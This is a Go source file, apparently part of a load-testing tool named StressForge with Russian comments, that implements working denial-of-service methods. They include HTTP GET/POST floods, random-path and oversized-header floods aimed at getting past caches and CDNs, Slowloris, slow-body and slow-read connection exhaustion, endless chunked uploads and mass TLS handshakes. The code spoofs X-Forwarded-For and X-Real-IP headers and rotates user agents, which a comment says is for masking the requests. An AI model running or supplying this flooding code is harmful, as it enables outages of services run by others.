package stress

import (
	"context"
	"crypto/tls"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/http"
	"strconv"
	"strings"
	"sync"
	"time"

	"stressforge/internal/i18n"
)

// userAgents — набор для маскировки запросов.
var userAgents = []string{
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
	"Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
	"curl/8.7.1",
	"Wget/1.21.4",
	"Mozilla/5.0 (compatible; StressForge/1.0; +https://uf0rs.studio/)",
}

var randPaths = []string{
	"/", "/index.html", "/index.php", "/api/v1/health", "/api/users", "/assets/app.js",
	"/style.css", "/favicon.ico", "/robots.txt", "/search?q=test", "/catalog?page=2",
	"/wp-login.php", "/admin", "/login", "/static/img/logo.png", "/feed", "/?cachebust=",
}

func randPath() string {
	p := randPaths[rand.Intn(len(randPaths))]
	if strings.HasSuffix(p, "=") {
		p += randStr(8)
	}
	return p
}

// dialTLS — соединение с TLS (без проверки сертификата: тест своих серверов).
// Контекст соблюдается: dial и handshake прерываются вместе с тестом.
func dialTLS(ctx context.Context, host string, port int) (net.Conn, error) {
	d := &net.Dialer{Timeout: 10 * time.Second}
	addr := net.JoinHostPort(host, strconv.Itoa(port))
	raw, err := d.DialContext(ctx, "tcp", addr)
	if err != nil {
		return nil, err
	}
	tc := tls.Client(raw, &tls.Config{
		InsecureSkipVerify: true,
		ServerName:         host,
		MinVersion:         tls.VersionTLS10,
	})
	if err := tc.HandshakeContext(ctx); err != nil {
		raw.Close()
		return nil, err
	}
	return tc, nil
}

// dialTCP обычное TCP-соединение.
func dialTCP(ctx context.Context, host string, port int) (net.Conn, error) {
	d := &net.Dialer{Timeout: 10 * time.Second}
	return d.DialContext(ctx, "tcp", net.JoinHostPort(host, strconv.Itoa(port)))
}

func isTLSScheme(t Target) bool { return t.Scheme == "https" }

// newHTTPClient клиент с транспортом под флуд.
func newHTTPClient(keepAlive bool, timeout time.Duration) (*http.Client, *http.Transport) {
	tr := &http.Transport{
		MaxIdleConns:        4096,
		MaxIdleConnsPerHost: 1024,
		DisableCompression:  true,
		DisableKeepAlives:   !keepAlive,
		TLSClientConfig:     &tls.Config{InsecureSkipVerify: true, MinVersion: tls.VersionTLS10},
		DialContext: (&net.Dialer{
			Timeout:   10 * time.Second,
			KeepAlive: 30 * time.Second,
		}).DialContext,
	}
	return &http.Client{Transport: tr, Timeout: timeout, CheckRedirect: func(*http.Request, []*http.Request) error {
		return http.ErrUseLastResponse
	}}, tr
}

// httpFlood — основной поток HTTP-запросов.
type httpFloodCfg struct {
	Method    string // GET / POST
	Body      func() []byte
	BigHeader bool // сотни заголовков в каждом запросе
	RandPath  bool // случайный путь
	KeepAlive bool
	Timeout   time.Duration
	ExtraHdr  bool // X-Forwarded-For / UA
}

func httpFlood(ctx context.Context, t Target, p Params, s *Stats, cfg httpFloodCfg) {
	threads := p.Threads
	if threads <= 0 {
		threads = 10
	}
	if cfg.Timeout == 0 {
		cfg.Timeout = 20 * time.Second
	}
	lim := newLimiter(ctx, p.RPS)
	client, tr := newHTTPClient(cfg.KeepAlive, cfg.Timeout)
	defer tr.CloseIdleConnections()

	var wg sync.WaitGroup
	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			fails := 0
			for ctx.Err() == nil {
				if !lim.wait() {
					return
				}
				s.Requests.Add(1)
				if err := oneHTTP(ctx, client, t, cfg, s); err != nil {
					s.RecordErr(err)
					if !backoffSleep(ctx, &fails) {
						return
					}
				} else {
					resetBackoff(&fails)
				}
			}
		}()
	}
	wg.Wait()
}

func oneHTTP(ctx context.Context, client *http.Client, t Target, cfg httpFloodCfg, s *Stats) error {
	path := t.Path
	if cfg.RandPath {
		path = randPath()
	}
	var body io.Reader
	if cfg.Body != nil {
		body = strings.NewReader(string(cfg.Body()))
	}
	req, err := http.NewRequestWithContext(ctx, cfg.Method, t.Scheme+"://"+t.HostPort()+path, body)
	if err != nil {
		return err
	}
	req.Header.Set("User-Agent", userAgents[rand.Intn(len(userAgents))])
	req.Header.Set("Accept", "*/*")
	if cfg.ExtraHdr {
		req.Header.Set("X-Forwarded-For", randIP())
		req.Header.Set("X-Real-IP", randIP())
		req.Header.Set("Accept-Language", "en-US,en;q=0.9,ru;q=0.8")
		req.Header.Set("Cache-Control", "no-cache")
		req.Header.Set("Pragma", "no-cache")
	}
	if cfg.BigHeader {
		for i := 0; i < 120; i++ {
			req.Header.Set(fmt.Sprintf("X-Sf-%03d", i), randStr(24))
		}
	}
	resp, err := client.Do(req)
	if err != nil {
		return err
	}
	n, _ := io.Copy(io.Discard, io.LimitReader(resp.Body, 2<<20))
	s.Bytes.Add(n)
	resp.Body.Close()
	return nil
}

// HttpPing — один запрос, замер задержки (самый слабый метод).
func HttpPing(ctx context.Context, t Target, p Params, s *Stats) {
	client, tr := newHTTPClient(false, 15*time.Second)
	defer tr.CloseIdleConnections()
	start := time.Now()
	s.Requests.Add(1)
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, t.URL(), nil)
	if err != nil {
		s.RecordErr(err)
		return
	}
	resp, err := client.Do(req)
	if err != nil {
		s.RecordErr(err)
		s.SetNote(i18n.T("нет ответа", "no response"))
		return
	}
	n, _ := io.Copy(io.Discard, io.LimitReader(resp.Body, 4<<20))
	s.Bytes.Add(n)
	resp.Body.Close()
	lat := time.Since(start).Milliseconds()
	s.SetNote(fmt.Sprintf(i18n.T("%d мс, HTTP %d", "%d ms, HTTP %d"), lat, resp.StatusCode))
}

// HttpGet — GET-поток. При RPS=0 («Максимум») — без keep-alive:
// свежее соединение на каждый запрос (мощнее для сервера).
func HttpGet(ctx context.Context, t Target, p Params, s *Stats) {
	httpFlood(ctx, t, p, s, httpFloodCfg{Method: http.MethodGet, KeepAlive: p.RPS != 0, Timeout: 20 * time.Second})
}

// HttpPost — POST-поток с телом; при RPS=0 — без keep-alive.
func HttpPost(ctx context.Context, t Target, p Params, s *Stats) {
	httpFlood(ctx, t, p, s, httpFloodCfg{
		Method:    http.MethodPost,
		Body:      func() []byte { return []byte("data=" + randStr(256)) },
		KeepAlive: p.RPS != 0, Timeout: 20 * time.Second,
	})
}

// HttpMultiPath — случайные пути и заголовки (обход кэша/CDN-правил).
func HttpMultiPath(ctx context.Context, t Target, p Params, s *Stats) {
	httpFlood(ctx, t, p, s, httpFloodCfg{
		Method: http.MethodGet, RandPath: true, ExtraHdr: true,
		KeepAlive: true, Timeout: 20 * time.Second,
	})
}

// HttpHeader — запросы с сотнями заголовков.
func HttpHeader(ctx context.Context, t Target, p Params, s *Stats) {
	httpFlood(ctx, t, p, s, httpFloodCfg{
		Method: http.MethodGet, BigHeader: true, RandPath: true, ExtraHdr: true,
		KeepAlive: false, Timeout: 20 * time.Second,
	})
}

// rawStart отправляет начало запроса и возвращает соединение.
func rawStart(ctx context.Context, t Target, tlsMode bool) (net.Conn, error) {
	if tlsMode || isTLSScheme(t) {
		return dialTLS(ctx, t.Host, t.Port)
	}
	return dialTCP(ctx, t.Host, t.Port)
}

// Slowloris — соединения держатся открытыми, заголовки докачиваются по частям.
func Slowloris(ctx context.Context, t Target, p Params, s *Stats) {
	threads := p.Threads
	if threads <= 0 {
		threads = 100
	}
	interval := time.Duration(p.ExtraInt("interval_ms", 10000)) * time.Millisecond
	tlsMode := p.ExtraInt("tls", 0) == 1

	var wg sync.WaitGroup
	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			fails := 0
			for ctx.Err() == nil {
				conn, err := rawStart(ctx, t, tlsMode)
				if err != nil {
					s.RecordErr(err)
					if !backoffSleep(ctx, &fails) {
						return
					}
					continue
				}
				resetBackoff(&fails)
				s.Active.Add(1)
				s.Requests.Add(1)
				path := t.Path
				if path == "" {
					path = "/"
				}
				head := fmt.Sprintf("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: */*\r\n",
					path, t.HostPort(), userAgents[rand.Intn(len(userAgents))])
				if _, err := conn.Write([]byte(head)); err != nil {
					conn.Close()
					s.Active.Add(-1)
					s.RecordErr(err)
					continue
				}
				// докидываем по одному заголовку, пока контекст жив
				for ctx.Err() == nil {
					if !sleepOrDone(ctx, interval) {
						break
					}
					h := fmt.Sprintf("X-Sf-%d: %s\r\n", rand.Intn(100000), randStr(16))
					if _, err := conn.Write([]byte(h)); err != nil {
						break
					}
				}
				conn.Close()
				s.Active.Add(-1)
				if ctx.Err() != nil {
					return
				}
			}
		}()
	}
	wg.Wait()
}

// SlowBody — заголовки полные, тело POST докачивается по байтам.
func SlowBody(ctx context.Context, t Target, p Params, s *Stats) {
	threads := p.Threads
	if threads <= 0 {
		threads = 50
	}
	interval := time.Duration(p.ExtraInt("interval_ms", 400)) * time.Millisecond
	tlsMode := p.ExtraInt("tls", 0) == 1

	var wg sync.WaitGroup
	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			fails := 0
			for ctx.Err() == nil {
				conn, err := rawStart(ctx, t, tlsMode)
				if err != nil {
					s.RecordErr(err)
					if !backoffSleep(ctx, &fails) {
						return
					}
					continue
				}
				resetBackoff(&fails)
				s.Active.Add(1)
				s.Requests.Add(1)
				path := t.Path
				if path == "" {
					path = "/"
				}
				head := fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 100000000\r\nConnection: keep-alive\r\n\r\n",
					path, t.HostPort(), userAgents[rand.Intn(len(userAgents))])
				if _, err := conn.Write([]byte(head)); err != nil {
					conn.Close()
					s.Active.Add(-1)
					s.RecordErr(err)
					continue
				}
				// байт за байтом, пока сервер не закроет или контекст не кончится
				for ctx.Err() == nil {
					if !sleepOrDone(ctx, interval) {
						break
					}
					if _, err := conn.Write([]byte{byte(rand.Intn(256))}); err != nil {
						break
					}
				}
				conn.Close()
				s.Active.Add(-1)
				if ctx.Err() != nil {
					return
				}
			}
		}()
	}
	wg.Wait()
}

// SlowRead — запрос полный, ответ читается очень медленно (соединения не освобождаются).
func SlowRead(ctx context.Context, t Target, p Params, s *Stats) {
	threads := p.Threads
	if threads <= 0 {
		threads = 30
	}
	interval := time.Duration(p.ExtraInt("interval_ms", 150)) * time.Millisecond
	tlsMode := p.ExtraInt("tls", 0) == 1

	var wg sync.WaitGroup
	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			fails := 0
			for ctx.Err() == nil {
				conn, err := rawStart(ctx, t, tlsMode)
				if err != nil {
					s.RecordErr(err)
					if !backoffSleep(ctx, &fails) {
						return
					}
					continue
				}
				resetBackoff(&fails)
				s.Active.Add(1)
				s.Requests.Add(1)
				path := t.Path
				if path == "" {
					path = "/"
				}
				req := fmt.Sprintf("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n",
					path, t.HostPort(), userAgents[rand.Intn(len(userAgents))])
				if _, err := conn.Write([]byte(req)); err != nil {
					conn.Close()
					s.Active.Add(-1)
					s.RecordErr(err)
					continue
				}
				buf := make([]byte, 64)
				for ctx.Err() == nil {
					conn.SetReadDeadline(time.Now().Add(30 * time.Second))
					n, err := conn.Read(buf)
					if n > 0 {
						s.Bytes.Add(int64(n))
					}
					if err != nil {
						break
					}
					if !sleepOrDone(ctx, interval) {
						break
					}
				}
				conn.Close()
				s.Active.Add(-1)
				if ctx.Err() != nil {
					return
				}
			}
		}()
	}
	wg.Wait()
}

// ChunkedStream — бесконечное chunked-тело POST (сервер ждёт конца).
func ChunkedStream(ctx context.Context, t Target, p Params, s *Stats) {
	threads := p.Threads
	if threads <= 0 {
		threads = 50
	}
	interval := time.Duration(p.ExtraInt("interval_ms", 300)) * time.Millisecond
	tlsMode := p.ExtraInt("tls", 0) == 1

	var wg sync.WaitGroup
	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			fails := 0
			for ctx.Err() == nil {
				conn, err := rawStart(ctx, t, tlsMode)
				if err != nil {
					s.RecordErr(err)
					if !backoffSleep(ctx, &fails) {
						return
					}
					continue
				}
				resetBackoff(&fails)
				s.Active.Add(1)
				s.Requests.Add(1)
				path := t.Path
				if path == "" {
					path = "/"
				}
				head := fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nContent-Type: application/octet-stream\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n",
					path, t.HostPort(), userAgents[rand.Intn(len(userAgents))])
				if _, err := conn.Write([]byte(head)); err != nil {
					conn.Close()
					s.Active.Add(-1)
					s.RecordErr(err)
					continue
				}
				chunk := fmt.Sprintf("%x\r\n%s\r\n", 64, randStr(64))
				for ctx.Err() == nil {
					if !sleepOrDone(ctx, interval) {
						break
					}
					if _, err := conn.Write([]byte(chunk)); err != nil {
						break
					}
					s.Bytes.Add(int64(len(chunk)))
				}
				conn.Close()
				s.Active.Add(-1)
				if ctx.Err() != nil {
					return
				}
			}
		}()
	}
	wg.Wait()
}

// TlsHandshake — массовое создание TLS-сессий (нагрузка на CPU сервера).
func TlsHandshake(ctx context.Context, t Target, p Params, s *Stats) {
	threads := p.Threads
	if threads <= 0 {
		threads = 30
	}
	delay := time.Duration(p.ExtraInt("delay_ms", 0)) * time.Millisecond
	lim := newLimiter(ctx, p.RPS)

	var wg sync.WaitGroup
	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			fails := 0
			for ctx.Err() == nil {
				if !lim.wait() {
					return
				}
				conn, err := dialTLS(ctx, t.Host, t.Port)
				if err != nil {
					s.RecordErr(err)
					if !backoffSleep(ctx, &fails) {
						return
					}
					continue
				}
				resetBackoff(&fails)
				s.Requests.Add(1)
				s.Active.Add(1)
				// сразу закрываем — важен сам факт рукопожатия
				conn.Close()
				s.Active.Add(-1)
				if delay > 0 && !sleepOrDone(ctx, delay) {
					return
				}
			}
		}()
	}
	wg.Wait()
}
